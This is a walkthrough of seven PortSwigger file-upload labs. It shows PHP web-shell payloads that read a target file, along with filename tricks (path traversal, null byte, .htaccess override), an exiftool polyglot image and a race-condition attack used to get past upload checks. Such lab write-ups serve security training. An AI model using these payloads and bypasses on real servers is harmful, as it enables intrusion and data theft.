

# LAB - 1

## Remote code execution via web shell upload

- About

  - This lab contains a vulnerable image upload function.
  - It doesn't perform any validation on the files users upload before storing them on the server's filesystem.
  - To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file `/home/carlos/secret`.
  - Submit this secret using the button provided in the lab banner.
  - You can log in to your own account using the following credentials: `wiener : peter`

**(a)** Login 

  - `wiener : peter`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d25bd706-6250-44da-a0de-726a29498d40)

- After Logging-IN

  - **Intercept** it

  - **Upload** the Picture

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fb94111d-43dc-4f1d-b423-735324827c74)

- After **Uploading**, you'll get a page.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/80277d35-6775-4bf8-9b93-10338f2772c8)

- Now, Click **Back to My Account**

  - You can observe that the Pic is **Updated**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/443d0474-72ab-48a2-8bfe-85e812648f10)

- In Burp, go to `Proxy > HTTP history`. Click the filter bar to open the Filter settings dialog. Under Filter by MIME type, enable the Images checkbox, then apply your changes.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d2d073a2-6da9-42ba-86f6-9444fa0d5566)

- **GET**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b785e9ef-e7d4-42da-9bb9-531a26ed3c08)

> **Send to Repeater**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/207b93a9-f598-4f4d-96b6-28955035a019)

**(b)** Upload File

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b68b8321-1383-4294-92f5-a043aed9a947)

- Modify the Filename : `myexploit.php`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/06a2424e-47bd-455a-a9c7-4b9267660e68)

- Now Copy the Image data, select it and delete it

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/bc35dc6f-0b18-4ce8-9871-44613c4f936e)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1f8cc3f2-1c8e-46d9-ba7e-81002cd631be)

- Write a PHP Script

  - `<?php echo file_get_contents('/home/carlos/secret'); ?>`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ec042f35-5fa1-429f-a92d-bdc87516cf79)

**(c)** Show File

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/db4fb11a-0037-493f-bc28-418830c5aaf1)

- Modify : `myexploit.php`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/37d9ebac-0cc2-42a7-a5ab-52d880d59107)

**(d)** Copy the Response

  - `Sqei0skZLQ6A06VeWa62gLhdYLbzGs53`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4239d419-3299-414e-9cec-72109f408e44)

- Now, Go to the Lab and Click : Submit Response

- Type the Copied Response

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f05119ae-7e06-41c9-849b-8c0eaf1664aa)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/977bf7c7-472d-4981-9672-83e64e38d720)

> SOLVED


***

# LAB - 2

## Web shell upload via Content-Type restriction bypass

- About

  - This lab contains a vulnerable image upload function.
  - It attempts to prevent users from uploading unexpected file types, but relies on checking user-controllable input to verify this.
  - To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file `/home/carlos/secret`. 
  - Submit this secret using the button provided in the lab banner.
  - You can log in to your own account using the following credentials: `wiener : peter`

**(a)** Login 

  - `wiener : peter`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d25bd706-6250-44da-a0de-726a29498d40)

- After Logging-IN

  - **Intercept** it

  - **Upload** the Picture

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fb94111d-43dc-4f1d-b423-735324827c74)

- After **Uploading**, you'll get a page.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/80277d35-6775-4bf8-9b93-10338f2772c8)

- Now, Click **Back to My Account**

  - You can observe that the Pic is **Updated**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/443d0474-72ab-48a2-8bfe-85e812648f10)

**(b)** GET

- In Burp, go to `Proxy > HTTP history` and notice that your image was fetched using a GET request to `/files/avatars/<YOUR-IMAGE>`. Send this request to Burp Repeater.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0291be7a-3453-4fb7-bbf1-3fc73fd8ad92)

- Creating : `myexploit.php`

  - `<?php echo file_get_contents('/home/carlos/secret'); ?>`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a811187d-f390-4337-a666-7bdf011de434)

- Attempt to upload this script as your avatar. 
- The response indicates that you are only allowed to upload files with the MIME type `image/jpeg` or `image/png`.

**(c)** POST

- In Burp, go back to the proxy history and find the `POST /my-account/avatar` request that was used to submit the file upload. 
- Send this to Burp Repeater.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e20fd9a1-d05c-4261-b5e4-24f9167a74ae)

- Send the request. Observe that the response indicates that your file was successfully uploaded.

- Switch to the other Repeater tab containing the `GET /files/avatars/<YOUR-IMAGE>` request. 
- In the path, replace the name of your image file with `myexploit.php` and send the request. 
- Observe that Carlos's secret was returned in the response.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1e31401b-2023-43f0-a28a-f27063a58aff)

> **Carlos's Secret** : `ndxDHKUrUYLqj4dAnAcWIkjxbuyIbzwu`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e438fc6c-c9bf-4c9a-8e2d-d211e3576f79)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/5531a8bc-527c-4856-a19b-dc0aa03bd047)
 
> SOLVED


***

# LAB - 3

## Web shell upload via path traversal

- About

  - This lab contains a vulnerable image upload function. 
  - The server is configured to prevent execution of user-supplied files, but this restriction can be bypassed by exploiting a secondary vulnerability.
  - To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file `/home/carlos/secret`.
  - Submit this secret using the button provided in the lab banner.
  - You can log in to your own account using the following credentials: `wiener : peter`

**(a)** Login 

  - `wiener : peter`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d25bd706-6250-44da-a0de-726a29498d40)

- After Logging-IN

  - **Intercept** it

  - **Upload** the Picture

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fb94111d-43dc-4f1d-b423-735324827c74)

- After **Uploading**, you'll get a page.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/80277d35-6775-4bf8-9b93-10338f2772c8)

- Now, Click **Back to My Account**

  - You can observe that the Pic is **Updated**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/443d0474-72ab-48a2-8bfe-85e812648f10)

**(b)** GET

- In Burp, go to `Proxy > HTTP history` and notice that your image was fetched using a GET request to `/files/avatars/<YOUR-IMAGE>`.
- Send this request to Burp Repeater.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/88e9771e-b0bb-4f61-bb78-f749539ce86a)

**(c)** POST

- On `POST`, create a file called `myexploit.php`, containing a script for fetching the contents of Carlos's secret.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/44ea892f-b01e-43dd-830e-5e6da796e419)

> Upload this script as your avatar. Notice that the website doesn't seem to prevent you from uploading PHP files.

- In Burp Repeater, go to the tab containing the `GET /files/avatars/<YOUR-IMAGE>` request. 
- In the path, replace the name of your image file with `myexploit.php` and send the request. 

> Observe that instead of executing the script and returning the output, the server has just returned the contents of the PHP file as plain text.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e67f841e-9d00-409c-b447-a891b01164cf)

- In Burp's proxy history, find the `POST /my-account/avatar` request that was used to submit the file upload and send it to Burp Repeater.

**(d)** POST Disposition

- In Burp Repeater, go to the tab containing the `POST /my-account/avatar` request
- Find the part of the request body that relates to your PHP file. 
- In the `Content-Disposition header`, change the filename to include a directory traversal sequence

  - `Content-Disposition: form-data; name="avatar"; filename="../myexploit.php"`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/64dccd61-df9c-40b7-a8cc-faf193e0633b)

> Send the request. 

> Notice that the response says the file `avatars/myexploit.php` has been uploaded. 

> This suggests that the server is stripping the directory traversal sequence from the file name.

**(e)** Obfuscate 

- Obfuscate the directory traversal sequence by URL encoding the forward slash (/) character, resulting in : `filename="..%2fexploit.php"`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0154d5bb-1054-4959-b7cb-83f324724dfe)

> This indicates that the **file name** is being **URL decoded by the server**.

- Now, go back to the Browser
  - Add : `/files/myexploit.php?cmd=ls`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f8035a4d-9cbb-4c7a-a5b7-db73ee3588fd)

- Again
  - Add : `/files/myexploit.php?cmd=whoami`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a4929bd6-ec87-43a7-a664-4df87b011484)

- Go back to the Burp Suite Proxy History

  - Select the Request Containing `whoami`
  - Send to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f16eff66-c1e2-4eed-94ec-d7027cf6f12f)
 
- Click : SEND

> **Carlos's Secret** : `rggsq4lH6CgJUBWBDVCPcUwlhuBQOTeb`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/35dfa4b9-0e43-429f-9da2-8f5f89130dc7)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/979e6e3f-6bcb-450e-84ef-1f2c032e7360)

> SOLVED


***

# LAB - 4

## Web shell upload via extension blacklist bypass

- About

  - This lab contains a vulnerable image upload function. 
  - Certain file extensions are blacklisted, but this defense can be bypassed due to a fundamental flaw in the configuration of this blacklist.
  - To solve the lab, upload a basic PHP web shell, then use it to exfiltrate the contents of the file `/home/carlos/secret`. 
  - Submit this secret using the button provided in the lab banner.
  - You can log in to your own account using the following credentials: `wiener : peter`

**(a)** Login 

  - `wiener : peter`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d25bd706-6250-44da-a0de-726a29498d40)

- After Logging-IN

  - **Intercept** it

  - **Upload** the Picture

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fb94111d-43dc-4f1d-b423-735324827c74)

- After **Uploading**, you'll get a page.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/80277d35-6775-4bf8-9b93-10338f2772c8)

- Now, Click **Back to My Account**

  - You can observe that the Pic is **Updated**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/443d0474-72ab-48a2-8bfe-85e812648f10)

**(b)** GET

- Send to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a57c7da5-bbab-45b9-b990-ea6146f0602c)

**(c)** POST

- Send to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e2976e75-85a9-4257-8f10-6ea48f35a376)

**(d)** Adding PHP
 
- Add : `<?php echo file_get_contents('/home/carlos/secret'); ?>` to the POST

- Change FileName - `myexploit.php`

![Screenshot (650)](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/9ed97a19-a495-465f-82a0-2af40190fb38)

> Attempt to upload this script as your avatar. 

> The response indicates that you are not allowed to upload files with a `.php` extension.

**(e)** Modify 

- Change the value of the `filename` parameter to `.htaccess`.
- Change the value of the `Content-Type` header to **text/plain**.
- Replace PHP : `AddType application/x-httpd-php .myexploit`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/21fc245a-eaf1-4243-bd0e-8713a4d6c9fc)

> **Successfully Uploaded**

**(f)** Go Back

- Click on the **BACK ARROW**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3a5fb4e8-ee12-4493-854a-235e71f76c77)

- Now Change the Filename : `myexploit.myexploit`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a0b07d75-0741-4b8f-a539-a28f3ebda5be)

> Now, it's been **Uploaded Successfully**

**(g)** Go to GET

- Change : `myexploit.myexploit`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1bb0ba62-b0b4-4002-81a2-0933c2470323)

- Carlos's Secret Code : `kr9Pvbeol2TCnOe8trs9D3t3tBAU9Wnt`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d520c86d-87db-42b5-97b3-52a99655eadc)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/311659b1-b415-4e6e-ae0e-f2bfa145e283)

> SOLVED


***

# LAB - 5

## Web shell upload via extension blacklist bypass

- About

  - This lab contains a vulnerable image upload function. 
  - Certain file extensions are blacklisted, but this defense can be bypassed using a classic obfuscation technique.
  - To solve the lab, upload a basic PHP web shell, then use it to exfiltrate the contents of the file `/home/carlos/secret`. 
  - Submit this secret using the button provided in the lab banner.
  - You can log in to your own account using the following credentials: `wiener : peter`

**(a)** Login 

  - `wiener : peter`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d25bd706-6250-44da-a0de-726a29498d40)

- After Logging-IN

  - **Intercept** it

  - **Upload** the Picture

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fb94111d-43dc-4f1d-b423-735324827c74)

- After **Uploading**, you'll get a page.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/80277d35-6775-4bf8-9b93-10338f2772c8)

- Now, Click **Back to My Account**

  - You can observe that the Pic is **Updated**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/443d0474-72ab-48a2-8bfe-85e812648f10)

**(b)** GET

- Send to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/01c1e5f8-0ece-439b-ae9e-b573dc73a3f9)

**(c)** POST

- Send to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f518cf4a-4311-4d64-b1e8-889700c09d99)

**(d)** Modify

- Change Filename : `myexploit.php`

- Add PHP : `<?php echo file_get_contents('/home/carlos/secret'); ?>`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3478b15f-0e62-4b2d-80fd-a47ca9fddb59)

> Attempt to upload this script as your avatar. 

> The response indicates that you are only allowed to upload JPG and PNG files.

- Modify **Content-Disposition** : `filename="myexploit.php%00.jpg"`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0ce52287-a302-4c97-a238-700732c6c90b)

> **Uploaded Successfully**

**(e)** Go to GET

- Modify : `myexploit.php`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4dc131b4-9f6a-46ae-9b21-53de6c713b83)

- Send
- Carlos's Secret Code : `KocXh3VJU0IEsoodLD0IOXc5Zz7AVCk5`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/555e810c-384f-4222-a74b-4d4b760c99cf)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0f58540d-fd63-404f-82a0-89b95c755716)

> SOLVED


***

# LAB - 6

## Remote code execution via polyglot web shell upload

- About

  - This lab contains a vulnerable image upload function. 
  - Although it checks the contents of the file to verify that it is a genuine image, it is still possible to upload and execute server-side code.
  - To solve the lab, upload a basic PHP web shell, then use it to exfiltrate the contents of the file `/home/carlos/secret`. 
  - Submit this secret using the button provided in the lab banner.
  - You can log in to your own account using the following credentials: `wiener : peter`

**(a)** Create a PHP file

- Open a Terminal 

- Execute the command : `exiftool Screenshot360.png`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a3c9b337-5dfa-4def-9178-e739166e491a)

**(b)** Create a Comment

- Execute the command : `exiftool -comment="test" Screenshot360.png`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b179158f-b23b-4653-b93c-6331235f96f3)

- Check 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4f812240-2b86-463e-b2eb-9071948c7065)

**(c)** Update PHP File

- Execute the command : `exiftool -comment="<?php echo ' LOOK HERE ' . file_get_contents('/home/carlos/secret') . ' THE SECRET IS TO THE LEFT '; ?>" Screenshot360.png`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/303351a3-9549-48bf-a522-62ac8e4ad5ae)

- Check

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/728732d3-4a6d-45be-904a-cfcfb276bc3e)

**(d)** Create an Image File

- Execute the Command : `exiftool -comment="<?php echo ' LOOK HERE ' . file_get_contents('/home/carlos/secret') . ' THE SECRET IS TO THE LEFT '; ?>" Screenshot360.png -O myexploit.php`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/58d425c1-012a-4b83-ad8b-b40b78f133db)

- Check

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b930cec3-e4d6-45d3-8ddd-5e6c54be4982)

**(e)** Burp Suite Website

- Now, Go to Burp suites Default Website and Try Uploading a file for the Image

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/5cd38cf1-2543-41e1-bb55-79560ab9f1fa)

> We can Observe that `myexploit.php` is also being considered.

- Upload it 

![Screenshot 2024-02-11 144313](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ae532ea2-1811-4787-a51b-c575dd236405)

- Click : Go back to the **Home Page**

**(f)** Burp Suite Proxy History

- Click on the `GET` Method - `/files/avatars/myexploit.php`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b7f6c62d-9858-45e5-abc6-a21afde1bee0)

- We can observe the **Secret Code of Carlos** is **printed** in the `Response`

  - `a80u728JJChFUvKP4YH6FoQNvHGrbx8R`

**(g)** Go to the Website

- Submit Solution : `a80u728JJChFUvKP4YH6FoQNvHGrbx8R`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a5933c16-8063-4ec1-9ec1-0ea13f912991)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/891a20c1-d4fd-4f7e-95fc-5eadd6f58586)

> SOLVED



***

# LAB - 7

## Web shell upload via race condition

- About

  -  This lab contains a vulnerable image upload function. 
  - Although it performs robust validation on any files that are uploaded, it is possible to bypass this validation entirely by exploiting a race condition in the way it processes them.
  - To solve the lab, upload a basic PHP web shell, then use it to exfiltrate the contents of the file > /home/carlos/secret. 
  - Submit this secret using the button provided in the lab banner.
  - You can log in to your own account using the following credentials: `wiener : peter` 

**(a)** Login 

  - `wiener : peter`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d25bd706-6250-44da-a0de-726a29498d40)

- After Logging-IN

  - **Intercept** it

  - **Upload** the Picture

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fb94111d-43dc-4f1d-b423-735324827c74)

- After **Uploading**, you'll get a page.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/80277d35-6775-4bf8-9b93-10338f2772c8)

- Now, Click **Back to My Account**

  - You can observe that the Pic is **Updated**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/443d0474-72ab-48a2-8bfe-85e812648f10)

**(b)** Proxy History

- `GET` Method

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/9112a361-51ac-48f1-88cb-45ba6063cb62)

**(c)** Login

- While Uploading an `IMAGE File`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f6dc6952-5626-4924-a4b8-cf043f59c8cb)

- While Uploading a `NON-IMAGE file`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/9793b282-004a-4f6f-bea7-fe2af32eb3c6)

>Prevents you from uploading files that aren't images.

**(d)** Turbo Intruder

- If it's not already installed, install it from the `Extensions > BApp Store > Turbo Intruder > Insall`

- Now Go to Proxy History 
- Click on the **POST** Method that contains : `POST /my-account/avatar`

>  `Right Click on it > Extension > Turbo Intruder > Send to Turbo Intruder`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ee38c781-4d39-4f36-b8bd-6427cc6e31df)

- Page Opens

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/95b6a82d-49b5-4d7c-a316-0aaaed2f616f)

- Modify the code

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/685e8905-446e-4e37-8dcd-10b95d510982)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d15667d3-c0f6-4062-b8af-678e255938f0)


**(e)** Attack

- On the Bottom of the Turbo Intruder Page, Click : `ATTACK`

> When you Click : `ATTACK`, There will be `6 REQUESTS` with different Status codes.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d3075f43-b6f4-4b03-84e6-f63bce5ee9d8)

- **Carlos's Secret** Code : `vvuoumtYLpJVOcdgh0afO8WN1lANJH7O`

**(f)** Website

- Go to the Website and paste the Secret Code

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/60956bd6-d82c-4938-a86c-1f5ffd4df383)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/9cd54755-a9a6-4673-a02f-bc74e5d167a5)

> SOLVED


***



















